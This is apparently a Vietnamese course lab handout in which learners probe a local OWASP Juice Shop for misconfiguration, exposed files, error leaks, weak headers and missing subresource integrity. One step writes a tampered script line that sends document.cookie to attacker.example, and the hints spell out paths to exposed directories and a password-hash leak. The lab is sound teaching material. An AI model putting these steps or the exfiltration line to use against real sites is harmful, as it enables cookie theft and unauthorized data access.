# SEC-101-LAB03: Cấu hình sai, dữ liệu lộ & xử lý lỗi

**LO kiểm tra:** LO-3, LO-4 (LO-1 cho A08 ở Phần C2) · **Độ khó:** ★☆☆ (challenge 1–2 sao) · **Thời lượng:** 50 phút (+15 phút nếu làm phần tùy chọn)

Bài liên quan: L04 (A02, A03, A04, A08), L05 (A06, A09, A10).

## Môi trường
- Docker Desktop (hoặc Docker Engine) đã dùng ở LAB01.
- OWASP Juice Shop **v20.5.0** (image `bkimminich/juice-shop:v20.5.0`, phát hành 2026-11-28, có bản amd64 và arm64/Apple Silicon). Tên và số sao challenge trong lab này đã đối chiếu với file `data/static/challenges.yml` của tag `v20.5.0`.
- Trình duyệt Chrome hoặc Firefox có DevTools. `curl` (có sẵn trên macOS/Linux).
- Cài đặt (nếu container của LAB01/LAB02 đã tắt):

```bash
docker run --rm --name juice-shop -p 127.0.0.1:3000:3000 bkimminich/juice-shop:v20.5.0
```

Kiểm tra chỉ gắn loopback và đúng phiên bản (mở terminal khác):

```bash
docker port juice-shop
# mong đợi: 3000/tcp -> 127.0.0.1:3000
curl -s http://localhost:3000/rest/admin/application-version
# mong đợi: {"version":"20.5.0"}
```

- ⚠️ **Phạm vi:** chỉ thao tác trên `http://localhost:3000` (Juice Shop của chính bạn). Không thử các đường dẫn như `/ftp`, `/metrics`, `/infrastructure` trên website thật, trên hệ thống công ty/khách hàng, hay trên `projects/todo-app` (chưa có `scope.md`). Làm xong thì tắt container (`Ctrl+C`; cờ `--rm` sẽ tự xóa container).
- ℹ️ Tiến độ challenge mất khi container bị xóa. Hãy chụp màn hình Score Board (`http://localhost:3000/#/score-board`) trước khi tắt. Nếu một challenge đã "tự giải" ở LAB02 (ví dụ *Error Handling* thường được giải khi thử SQL injection), bạn **vẫn phải làm lại bước quan sát và ghi bước tái hiện** của lab này.

> Ghi chú của giảng viên: các lệnh `docker`/`curl` tới Juice Shop trong lab **chưa được chạy** trên máy soạn bài (máy không có Docker). Đường dẫn, điều kiện giải và kết quả mong đợi được đối chiếu với mã nguồn và test e2e của Juice Shop tag `v20.5.0`. Nếu bạn thấy kết quả khác, ghi vào bài nộp để giảng viên cập nhật.

## Nhiệm vụ

### Phần 0: Chuẩn bị (5 phút)
1. Mở `http://localhost:3000`, đóng hộp thoại chào mừng và cookie.
2. Tạo **tài khoản của riêng bạn** (Account → Login → *Not yet a customer?*), ví dụ `learner@sec101.local`. Không cần dùng tài khoản admin ở lab này.
3. Mở Score Board, lọc theo số sao 1–2 để thấy các challenge của lab.

### Phần A: A02 Security Misconfiguration: *Confidential Document* (★, bắt buộc)
4. Tìm một trang trong ứng dụng có **liên kết trỏ thẳng tới một file** (không phải tới một trang của ứng dụng). Ghi lại URL của file đó.
5. Từ URL đó, suy ra **thư mục chứa file** và mở thư mục ấy trong trình duyệt. Quan sát thứ bạn thấy.
6. Tìm và mở tài liệu có vẻ là tài liệu nội bộ/bí mật. Xác nhận Score Board báo challenge *Confidential Document* đã giải.
7. Dùng `curl -s -i <URL thư mục>` để lấy bằng chứng dạng text (dòng trạng thái + vài dòng đầu).

### Phần B: A02/A10: *Error Handling* (★, bắt buộc)
8. Cũng trong thư mục ở Phần A, thử mở một file **không phải** `.md` hoặc `.pdf`. Hoặc thử đổi URL/tham số API thành giá trị sai kiểu. Mục tiêu là làm ứng dụng sinh ra lỗi không được xử lý gọn gàng.
9. Ghi lại: mã HTTP, thông điệp lỗi, **những thông tin nội bộ bị lộ** (đường dẫn file trên server, tên thư viện/framework, phiên bản). Xác nhận challenge *Error Handling* đã giải.
10. Trả lời: thông tin nào ở bước 9 có ích cho kẻ tấn công, và vì sao? (gợi ý: phiên bản liên quan A03)

### Phần C: A02: quan sát security header (bắt buộc, không phải challenge)
11. Chạy `curl -s -I http://localhost:3000/` và lập bảng: header bảo mật nào **có**, header nào **thiếu** trong danh sách: `Content-Security-Policy`, `Strict-Transport-Security`, `X-Content-Type-Options`, `X-Frame-Options`, `Access-Control-Allow-Origin`.
12. Với `Access-Control-Allow-Origin`, ghi giá trị và giải thích bằng một câu vì sao giá trị đó là cấu hình đáng ngờ.
   (Lưu ý: thiếu HSTS trên `http://localhost` là bình thường. Hãy ghi chú điều này thay vì tính là lỗi.)

### Phần C2: A08: kiểm tra toàn vẹn bằng SRI (bắt buộc, LO-1, 5 phút, chạy cục bộ, không cần Juice Shop)
Mục tiêu: thấy tận mắt vì sao A08:2025 Software or Data Integrity Failures yêu cầu "kiểm chứng trước khi tin". Dùng lại lệnh SRI ở L04 mục 3.4, chạy trong một thư mục tạm trên máy bạn.

12a. Tạo file và tính giá trị SRI:
```bash
printf 'console.log("hello")\n' > lib.js
echo "sha384-$(openssl dgst -sha384 -binary lib.js | openssl base64 -A)"
```
12b. Giả lập việc ai đó sửa file trên CDN (chỉ sửa file cục bộ của bạn), rồi tính lại:
```bash
printf 'console.log("hello");fetch("https://attacker.example/?c="+document.cookie)\n' > lib.js
echo "sha384-$(openssl dgst -sha384 -binary lib.js | openssl base64 -A)"
```
12c. Trả lời 3 câu (mỗi câu 1–2 dòng):
   1. Hai giá trị ở 12a và 12b có giống nhau không? Nếu trang web khai báo `integrity` bằng giá trị ở 12a, trình duyệt sẽ làm gì với file ở 12b?
   2. Nếu thẻ `<script src="https://cdn...">` **không** có thuộc tính `integrity` thì chuyện gì xảy ra? Vì sao đó là A08 chứ không phải A03?
   3. Kể **một** điểm "nhận rồi tin luôn" khác mà QA có thể kiểm tra cho A08 (gợi ý: L04 mục 2.4 và mục 4).

### Phần D: tùy chọn (chọn ít nhất 1 nếu tổng số challenge của bạn ở LAB01–LAB03 chưa đủ 5)
| # | Challenge (v20.5.0) | Sao | Hạng mục chính (OWASP 2025) | Đề bài |
|---|---|---|---|---|
| D1 | *Exposed Metrics* | ★ | A02 (Juice Shop xếp vào "Observability Failures"; A09/A01 chấp nhận nếu lập luận được, xem L05 mục 2.2) | Tìm endpoint cung cấp số liệu cho hệ thống giám sát Prometheus |
| D2 | *Privacy Policy* | ★ | (khởi động; không phải lỗ hổng) | Đọc chính sách quyền riêng tư của shop |
| D3 | *Password Hash Leak* | ★★ | A01 (API trả thừa dữ liệu) + A04 | Lấy được hash mật khẩu của **chính tài khoản bạn** từ một REST API |
| D4 | *Weird Crypto* | ★★ | A04 | Báo cho shop (qua form Customer Feedback) một thuật toán/thư viện mà shop dùng sai cách |
| D5 | *Misplaced IaC Files* | ★★ | A02 (ảnh hưởng A03/A08) | Truy cập file Infrastructure as Code bị đóng gói nhầm vào ứng dụng web |

Gợi ý: làm D3 trước D4, vì kết quả D3 cho bạn manh mối cho D4.

### Phần E: phân tích nguyên nhân & fix (LO-4, bắt buộc)
13. Với **mỗi** challenge bạn giải được trong lab này, điền một dòng vào bảng:

| Challenge | Hạng mục OWASP 2025 (+ CWE nếu biết) | Nguyên nhân gốc (1–2 câu) | Đề xuất fix phía dev (ít nhất 1) | Test case kiểm tra lại (1 câu: bước → kết quả mong đợi) |
|---|---|---|---|---|

14. Chọn **một** trong các phát hiện này làm ứng viên cho LAB04 và ghi lý do chọn.

## Gợi ý

**Phần A: Confidential Document**
<details><summary>Gợi ý 1</summary>Trang <i>About Us</i> có một liên kết tới điều khoản sử dụng. Rê chuột lên liên kết để xem nó trỏ tới đâu.</details>
<details><summary>Gợi ý 2</summary>Liên kết trỏ tới một file <code>.md</code> trong một thư mục có tên giống một giao thức truyền file cũ. Xóa tên file ở cuối URL.</details>
<details><summary>Gợi ý 3</summary>Mở <code>http://localhost:3000/ftp</code>. Tài liệu bạn cần nói về kế hoạch mua lại công ty khác.</details>

**Phần B: Error Handling**
<details><summary>Gợi ý 1</summary>Thư mục ở Phần A chỉ cho phép tải file <code>.md</code> và <code>.pdf</code>. Chuyện gì xảy ra nếu bạn xin một file có đuôi khác?</details>
<details><summary>Gợi ý 2</summary>Bấm vào file <code>eastere.gg</code> trong danh sách. Đọc kỹ trang lỗi: tiêu đề trang, thông điệp, và các dòng bắt đầu bằng <code>at ...</code>.</details>

**Phần C: Header**
<details><summary>Gợi ý 1</summary><code>curl -I</code> chỉ lấy header. Header không phân biệt chữ hoa/thường; dùng <code>| grep -i</code> để lọc.</details>
<details><summary>Gợi ý 2</summary>Giá trị <code>*</code> của <code>Access-Control-Allow-Origin</code> nghĩa là gì với một API có dữ liệu riêng của người dùng? (CORS: Cross-Origin Resource Sharing, cơ chế cho phép trang ở domain khác đọc response.)</details>

**Phần C2: SRI (A08)**
<details><summary>Gợi ý 1</summary>Chỉ cần đổi một ký tự trong file là hash SHA-384 đổi hoàn toàn. Trình duyệt tính hash của file tải về rồi so với giá trị trong <code>integrity</code>.</details>
<details><summary>Gợi ý 2</summary>A03 nhìn cả chuỗi cung ứng (thành phần nào, phiên bản nào, có lỗ hổng không). A08 nhìn vào từng điểm hệ thống <b>nhận một thứ rồi tin luôn</b> mà không kiểm chứng toàn vẹn. Các điểm khác: gói npm, image Docker, body API có trường thừa.</details>

**D1 Exposed Metrics**
<details><summary>Gợi ý 1</summary>Prometheus mặc định "cào" (scrape) số liệu ở một đường dẫn rất dễ đoán.</details>
<details><summary>Gợi ý 2</summary>Đường dẫn trùng với tên của khái niệm "số liệu" trong tiếng Anh, số nhiều.</details>

**D2 Privacy Policy**
<details><summary>Gợi ý 1</summary>Đăng nhập, mở menu Account, tìm mục <i>Privacy &amp; Security</i>.</details>

**D3 Password Hash Leak**
<details><summary>Gợi ý 1</summary>Khi đã đăng nhập, mở DevTools → Network, tải lại trang. Tìm một request tới API trả về thông tin của "người dùng hiện tại".</details>
<details><summary>Gợi ý 2</summary>Endpoint đó nhận một tham số tùy chọn cho phép <b>chọn trường</b> muốn lấy. Tên tham số thường gặp trong các API kiểu này là gì?</details>
<details><summary>Gợi ý 3</summary>Thử thêm <code>?fields=id,email,...</code> vào endpoint <code>/rest/user/whoami</code>. Trường bạn cần có tên giống ô nhập lúc đăng nhập.</details>

**D4 Weird Crypto**
<details><summary>Gợi ý 1</summary>Hash bạn lấy được ở D3 dài bao nhiêu ký tự hex? Thuật toán băm nào cho ra đúng độ dài đó?</details>
<details><summary>Gợi ý 2</summary>32 ký tự hex = 128 bit. Gửi tên thuật toán đó trong ô Comment của form Customer Feedback (<code>/#/contact</code>), kèm một câu giải thích vì sao không nên dùng nó cho mật khẩu.</details>

**D5 Misplaced IaC Files**
<details><summary>Gợi ý 1</summary>Công cụ IaC/container lưu cấu hình ở các thư mục có tên rất dễ đoán. Thử một từ tiếng Anh nghĩa là "hạ tầng".</details>
<details><summary>Gợi ý 2</summary>Mở <code>http://localhost:3000/infrastructure</code> rồi mở một file như <code>Dockerfile</code>. <b>Chỉ đọc để nhận biết loại file bị lộ.</b> Lab này không yêu cầu dùng bất kỳ thông tin nào trong đó để tấn công tiếp.</details>

## Tiêu chí hoàn thành
- [ ] Juice Shop chạy đúng **v20.5.0**, chỉ lắng nghe `127.0.0.1:3000` (dán output `docker port juice-shop` và lệnh kiểm tra phiên bản).
- [ ] Giải được *Confidential Document* và *Error Handling*, có ảnh Score Board hoặc thông báo "You successfully solved a challenge".
- [ ] Mỗi challenge đã giải có **bước tái hiện** đủ để người khác làm lại được (URL cụ thể, thao tác, kết quả quan sát), kèm bằng chứng text (`curl -i` hoặc tab Network).
- [ ] Bảng header Phần C đúng với thực tế, có giải thích cho `Access-Control-Allow-Origin`.
- [ ] Phần C2 (A08): có hai giá trị SRI ở 12a/12b và trả lời đủ 3 câu ở 12c (LO-1).
- [ ] Bảng Phần E có đủ hạng mục OWASP 2025, nguyên nhân gốc, ít nhất 1 fix và 1 test case kiểm tra lại **cho mỗi** challenge đã giải (LO-4).
- [ ] Tổng số challenge 1–2 sao đã giải ở LAB01 + LAB02 + LAB03 **≥ 5** (LO-3).
- [ ] Không thao tác ngoài `localhost:3000`. Bài nộp không chứa token/cookie (che bằng `<REDACTED>`).

## Nộp bài
Tạo file `training/learners/<người-học>/SEC-101/LAB03-notes.md` gồm:
1. Output kiểm tra phiên bản.
2. Với mỗi challenge: bước tái hiện + bằng chứng (đoạn `curl -i` rút gọn hoặc ảnh chụp).
3. Câu trả lời bước 10, bảng Phần C và phần trả lời Phần C2 (hai giá trị SRI + 3 câu ở 12c).
4. Bảng Phần E và phát hiện chọn cho LAB04 (bước 14).

Lời giải: `labs/solutions/LAB03-solution.md`
